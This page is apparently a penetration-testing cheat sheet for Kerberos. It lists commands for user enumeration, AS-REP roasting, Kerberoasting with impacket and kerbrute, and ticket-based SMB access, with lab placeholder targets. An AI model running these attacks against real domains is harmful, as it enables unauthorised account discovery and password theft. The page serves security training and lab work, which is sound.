---
title: "Kerberos Cheat Sheet: Enumeration, Access and Attack Paths"
description: "Find valid domain principals and request roastable material, keeping account discovery, ticket retrieval and password recovery distinct."
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# Kerberos

**Default ports:** 88/TCP and UDP; related password service 464/TCP and UDP

Find valid domain principals and request roastable material, keeping account discovery, ticket retrieval and password recovery distinct.

## Quick start

{% code title="Bash variables" overflow="wrap" %}
```bash
TARGET=192.0.2.10
DOMAIN=lab.example
USER=analyst
```
{% endcode %}


{% code title="Identify the KDC and locate its DNS name" overflow="wrap" %}
```bash
nmap -sV -p 88 "$TARGET"
dig @"$TARGET" "_kerberos._tcp.$DOMAIN" SRV +short
```
{% endcode %}


<details open>

<summary>User discovery and AS-REP roasting</summary>

{% code title="Check a short candidate username list" overflow="wrap" %}
```bash
kerbrute userenum --dc "$TARGET" -d "$DOMAIN" users.txt
```
{% endcode %}


User enumeration checks Kerberos responses. Rate and scope still matter; this does not validate a password.

{% code title="Request AS-REPs for candidates without preauthentication" overflow="wrap" %}
```bash
impacket-GetNPUsers "$DOMAIN/" -dc-ip "$TARGET" -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
```
{% endcode %}


Only accounts with preauthentication disabled return roastable AS-REP material. A valid username alone is insufficient. Impacket distributions may expose the same script as `GetNPUsers.py`.

</details>

<details open>

<summary>SPNs and Kerberoasting with an account</summary>

{% code title="List SPNs; password is prompted" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET"
```
{% endcode %}


{% code title="Request service tickets for discovered SPNs" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET" -request -outputfile tgs.txt
```
{% endcode %}


Returned service tickets can be tested offline against a bounded password list. Select the cracking mode from the actual hash format and encryption type; do not assume every ticket is RC4.

</details>

<details open>

<summary>Ticket-based access and next steps</summary>

{% code title="Use an existing ccache with hostname-based SMB access" overflow="wrap" %}
```bash
export KRB5CCNAME="$PWD/analyst.ccache"
impacket-smbclient -k -no-pass "$DOMAIN/$USER@dc01.$DOMAIN"
```
{% endcode %}


Use a hostname matching the service principal. Resolve the domain and DC correctly and align the client clock. The cache must hold a suitable ticket; setting an environment variable does not create one. Delegation and domain escalation continue in the Active Directory section.

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| KRB_AP_ERR_SKEW | Compare client and KDC time; fix the clock and retry. |
| KDC_ERR_PREAUTH_REQUIRED | The account requires preauthentication; that candidate is not AS-REP roastable by this method. |
| KDC_ERR_S_PRINCIPAL_UNKNOWN | Check hostname, requested SPN and realm; an IP often cannot replace the service hostname. |

## References and next steps

- [Kerbrute upstream](https://github.com/ropnop/kerbrute)
- [Impacket GetNPUsers](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
- [Impacket GetUserSPNs](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- [AS-REP roasting: Forest](../hackthebox/windows-easy/forest-hackthebox-writeup.md)
- [Kerberoasting: Active](../hackthebox/windows-easy/active-hackthebox-writeup.md)
- [Kerberos attack methodology](../active-directory/kerberos/README.md)
